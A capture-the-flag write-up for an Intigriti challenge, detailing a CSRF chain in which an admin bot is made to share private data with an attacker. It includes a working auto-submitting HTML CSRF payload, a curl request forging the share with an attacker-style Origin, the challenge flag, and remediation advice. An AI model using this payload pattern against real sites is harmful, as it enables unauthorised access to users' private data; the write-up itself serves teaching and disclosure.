# Intigriti LeakyJar — June 2026 Bonus Challenge

**Challenge:** Intigriti LeakyJar  
**Author:** ProxyNomadd  
**Bug class:** CWE-352 Cross-Site Request Forgery (CSRF)  
**Status:** Accepted — `INTIGRITI-FOC1KAC4`  
**Flag:** `INTIGRITI{019ef404-1e44-7748-bdcf-ca7b12dbfee0}`

---

## TL;DR

A 4-line HTML page stole the admin's private data by chaining three misconfigurations:

1. `POST /share` had **no CSRF token**
2. Session cookie had **`SameSite=None`** (sent on cross-site requests)
3. `/submit` made the **admin bot visit any HTTPS URL**

Hosting the payload and sending the URL to `/submit` caused the admin's own browser to silently share the admin's private recipe box with the attacker — zero interaction, no XSS, no IDOR.

---

## The App

A Flask "recipe box" site. Key routes:

| Route | Purpose |
|---|---|
| `POST /share` | Share the logged-in user's box with a given `username` |
| `GET /vault/<uuid>` | View a shared recipe box (access-controlled) |
| `POST /submit` | Admin bot visits the supplied `https://` URL |

Access control on `/vault/<uuid>` was correct — no IDOR. The only way to read the admin's box was to make the **admin share it themselves**.

---

## The Vulnerability

Three conditions confirmed manually:

**1. No CSRF token**
```html
<!-- /vault contains: -->
<form method="POST" action="/share">
  <input name="username">
</form>
<!-- No hidden token field. -->
```

**2. No Origin/Referer validation**
```bash
curl -b <victim-cookie> -X POST https://leakyjar.intigriti.io/share \
     -H "Origin: https://evil.attacker.example" \
     --data-urlencode "username=<attacker>"
# -> HTTP 302 — share recorded, no rejection
```

**3. SameSite=None session cookie**
```
Set-Cookie: session=...; Secure; HttpOnly; Path=/; SameSite=None
```

`SameSite=None` means the cookie is attached to cross-site top-level POST navigations in all modern browsers — exactly what an auto-submitting form triggers.

---

## Attack Chain

```
Attacker                          Admin bot
────────                          ─────────
1. Register account               
2. Build CSRF page auto-POSTing   
   /share?username=attacker        
3. Host page at public HTTPS URL  
4. Submit URL to /submit  ──────► Bot opens page
                                   Browser auto-fires POST /share
                                   Admin's SameSite=None cookie attached
                                   ──► Admin's box shared with attacker
5. Log in as attacker
6. /vault → "Shared with you"
   → admin's recipe box → flag ✅
```

---

## Payload

```html
<!doctype html>
<html><body>
<form id="f" action="https://leakyjar.intigriti.io/share" method="POST">
  <input type="hidden" name="username" value="your_attacker_account">
</form>
<script>document.getElementById('f').submit();</script>
</body></html>
```

See [`payload.html`](payload.html) — the exact file used (account `black0ut_poc`).

---

## Automated Re-verification

[`leakyjar_csrf_verify.py`](leakyjar_csrf_verify.py) — end-to-end exploit script:

- Registers a fresh random attacker account
- Builds and hosts the CSRF page via GitHub (temp repo → `htmlpreview.github.io`)
- Submits to `/submit`, polls `/vault` for admin's shared box
- Extracts and prints the flag
- Cleans up the temp repo

```bash
pip install requests
python leakyjar_csrf_verify.py
# or with a prehosted page:
python leakyjar_csrf_verify.py --poc-url https://your.page/poc.html
```

---

## CVSS 4.0

`CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:P/VC:H/VI:L/VA:N/SC:N/SI:N/SA:N`

An attacker can read the private data of any logged-in user who opens an attacker-controlled page — including the admin. One-request, zero-interaction after the victim loads the page.

---

## Remediation

- Add a per-session unpredictable anti-CSRF token to `/share` and all state-changing POSTs
- Change session cookie to `SameSite=Lax` (or `Strict`)
- Validate `Origin`/`Referer` on state-changing requests

---

## Files

| File | Description |
|---|---|
| `README.md` | This writeup |
| `LEAKYJAR_SUBMISSION.md` | Intigriti submission (paste-ready format) |
| `payload.html` | CSRF auto-submit page |
| `leakyjar_csrf_verify.py` | Automated end-to-end exploit + cleanup |
| `RESEARCH_LOG.md` | Full methodology log including dead ends |

---

## Key Takeaway

`SameSite=None` session cookie + missing CSRF token + any "report a URL" bot feature = one-click data exfil from the highest-privilege account on the platform. This pattern appears in production apps, not just CTFs.

---

*Challenge by ProxyNomadd for Intigriti.*
